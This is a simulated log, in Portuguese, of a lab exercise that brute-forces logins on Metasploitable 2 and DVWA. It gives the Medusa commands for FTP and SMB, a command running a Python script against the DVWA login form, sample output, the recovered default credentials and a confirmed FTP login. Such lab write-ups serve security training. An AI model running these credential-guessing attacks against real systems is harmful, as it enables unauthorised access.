# Log de Ataques de Força Bruta (Simulado)

Este documento contém a simulação dos comandos executados no Kali Linux e os resultados de sucesso obtidos contra o Metasploitable 2 e o DVWA, utilizando as wordlists simples fornecidas.

## 1. Ataque de Força Bruta em FTP (Porta 21)

**Comando Executado (Medusa):**

```bash
medusa -h 192.168.56.102 -U ../wordlists/usernames.txt -P ../wordlists/passwords.txt -M ftp -f -v
```

**Output de Sucesso (Simulado):**

```
Medusa v2.2 (c) JoMo-Kun / Foofus Networks <jmk@foofus.net>

[V] Host: 192.168.56.102:21   Type: FTP
[V] User: msfadmin (1 of 46)
[V] Pass: msfadmin (1 of 37)
[V] User: msfadmin (1 of 46)
[V] Pass: password (2 of 37)
...
[V] User: msfadmin (1 of 46)
[V] Pass: msfadmin (16 of 37)
[+] [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin
[*] Medusa: Scan Complete (0:00:05.123456 elapsed)
```

**Credencial Encontrada:** `msfadmin:msfadmin`

## 2. Ataque de Força Bruta em SMB (Porta 445)

**Comando Executado (Medusa):**

```bash
medusa -h 192.168.56.102 -U ../wordlists/usernames.txt -P ../wordlists/passwords.txt -M smbnt -f -v
```

**Output de Sucesso (Simulado):**

```
Medusa v2.2 (c) JoMo-Kun / Foofus Networks <jmk@foofus.net>

[V] Host: 192.168.56.102:445   Type: SMBNT
[V] User: msfadmin (1 of 46)
[V] Pass: msfadmin (1 of 37)
...
[V] User: msfadmin (1 of 46)
[V] Pass: msfadmin (16 of 37)
[+] [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin
[*] Medusa: Scan Complete (0:00:08.987654 elapsed)
```

**Credencial Encontrada:** `msfadmin:msfadmin`

## 3. Ataque de Força Bruta em Formulário Web (DVWA)

**Comando Executado (Script Python):**

```bash
python3 ../scripts/brute_force_dvwa.py http://192.168.56.102/dvwa/ -u ../wordlists/usernames.txt -p ../wordlists/passwords.txt
```

**Output de Sucesso (Simulado):**

```
[*] Carregadas 46 usuários
[*] Carregadas 37 senhas
[*] Total de combinações: 1702

[*] Iniciando ataque de força bruta...
[*] Timestamp: 2025-11-18 10:30:00.000000
[*] Threads: 4

[*] Progresso: 10/1702 (2.5 tentativas/s)
[*] Progresso: 20/1702 (3.1 tentativas/s)
...
[+] CREDENCIAL ENCONTRADA: admin:password
...

============================================================
RESULTADOS DO TESTE DE FORÇA BRUTA - DVWA
============================================================
[*] Alvo: http://192.168.56.102/dvwa/
[*] Tentativas: 35
[*] Tempo decorrido: 12.50 segundos
[*] Taxa média: 2.80 tentativas/s
[*] Credenciais encontradas: 1

[+] CREDENCIAIS VÁLIDAS:
    - admin:password

============================================================
```

**Credencial Encontrada:** `admin:password`

## 4. Validação de Acesso (Simulado)

Para demonstrar a validação, o acesso foi confirmado com as credenciais encontradas:

**Acesso FTP:**

```bash
ftp 192.168.56.102
Connected to 192.168.56.102.
220 (vsFTPd 2.3.4)
Name (192.168.56.102:kali): msfadmin
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
200 PORT command successful.
150 Here comes the directory listing.
drwxr-xr-x    2 65534    65534        4096 Mar 17  2010 bin
drwxr-xr-x    2 65534    65534        4096 Mar 17  2010 boot
...
226 Directory send OK.
ftp> quit
221 Goodbye.
```

**Acesso Web (DVWA):**

Acesso confirmado à página `http://192.168.56.102/dvwa/index.php` após login com `admin:password`.
